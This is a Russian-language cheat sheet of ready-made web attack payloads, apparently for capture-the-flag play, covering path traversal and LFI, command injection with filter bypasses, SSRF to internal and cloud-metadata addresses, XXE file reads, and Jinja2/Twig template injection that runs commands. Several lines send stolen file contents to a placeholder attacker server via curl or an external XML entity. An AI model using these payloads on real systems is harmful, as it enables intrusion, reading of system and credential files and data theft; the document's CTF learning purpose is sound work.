# LFI / Path Traversal / Command Injection / SSRF / XXE — готовые строки

## Path Traversal / LFI (чтение файлов)
Признак: параметр с именем файла (`?file=`, `?page=`, `?doc=`, `?lang=`).
```
../../../../etc/passwd
....//....//....//etc/passwd            (обход фильтра ../ → ....//)
..%2f..%2f..%2fetc%2fpasswd             (url-encoded)
..%252f..%252f..%252fetc%252fpasswd     (двойное кодирование)
/etc/passwd
file:///etc/passwd
....\\....\\windows\\win.ini            (Windows)
../../../../etc/passwd%00               (нуль-байт, старый PHP)
php://filter/convert.base64-encode/resource=index.php   (прочитать исходник php)
php://filter/convert.base64-encode/resource=config
```
Частые цели: `/etc/passwd`, `/flag`, `/flag.txt`, `/app.py`, `index.php`, `config.php`, `/proc/self/environ`, `../../../../../../flag.txt`.

### Прочитать исходник PHP (там часто флаг/пароль)
```
php://filter/convert.base64-encode/resource=flag.php
php://filter/read=convert.base64-encode/resource=index
```
Потом раскодируй base64.

## Command Injection
Признак: сайт выполняет команду (ping, nslookup, конвертер, архиватор).
```
; id
| id
|| id
& id
&& id
`id`
$(id)
%0a id                                  (перевод строки)
; cat /flag.txt
| cat /flag*
; ls -la /
127.0.0.1; cat /etc/passwd
127.0.0.1 && cat flag*
```
Если пробелы фильтруются:
```
cat${IFS}/flag.txt
cat</flag.txt
{cat,/flag.txt}
```
Слепой (вывод не виден) — вытащи наружу или по времени:
```
; sleep 5
; curl https://ТВОЙ_СЕРВЕР/$(cat /flag.txt | base64)
; cat /flag.txt > /var/www/html/out.txt     (потом открой /out.txt)
```

## SSRF (сервер делает запрос за тебя)
Признак: параметр с URL (`?url=`, `?img=`, `?webhook=`).
```
http://127.0.0.1/
http://localhost/admin
http://127.0.0.1:8080/
http://169.254.169.254/latest/meta-data/        (облачные метаданные AWS)
http://metadata.google.internal/                  (GCP)
file:///etc/passwd
http://0.0.0.0:80/
http://[::1]/
http://2130706433/                                 (= 127.0.0.1 числом)
gopher://127.0.0.1:6379/_...                        (для Redis)
```

## XXE (XML-вход)
Признак: отправляешь XML (`Content-Type: application/xml`).
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<foo>&xxe;</foo>
```
Чтение исходника через base64:
```xml
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=index.php">]>
<foo>&xxe;</foo>
```
Слепой XXE — наружу:
```xml
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://ТВОЙ_СЕРВЕР/?d=данные">]>
```

## SSTI (шаблонные инъекции)
Признак: твой ввод отражается, фреймворк на шаблонах. Проба:
```
{{7*7}}      ${7*7}      #{7*7}      <%= 7*7 %>      {{7*'7'}}
```
Вернулось `49` → Jinja2/Twig; `7777777` → Twig/Jinja со строкой.
### Jinja2 (Python / Flask) — выполнение команд
```
{{config}}
{{config.items()}}
{{ ''.__class__.__mro__[1].__subclasses__() }}
{{ cycler.__init__.__globals__.os.popen('id').read() }}
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('cat /flag.txt').read() }}
{{ get_flashed_messages.__globals__.__builtins__.open('/flag.txt').read() }}
```
### Twig (PHP)
```
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("cat /flag.txt")}}
```

Справочники: `05_REPOS/PayloadsAllTheThings/{File Inclusion,Command Injection,Server Side Request Forgery,XXE Injection,Server Side Template Injection}/`
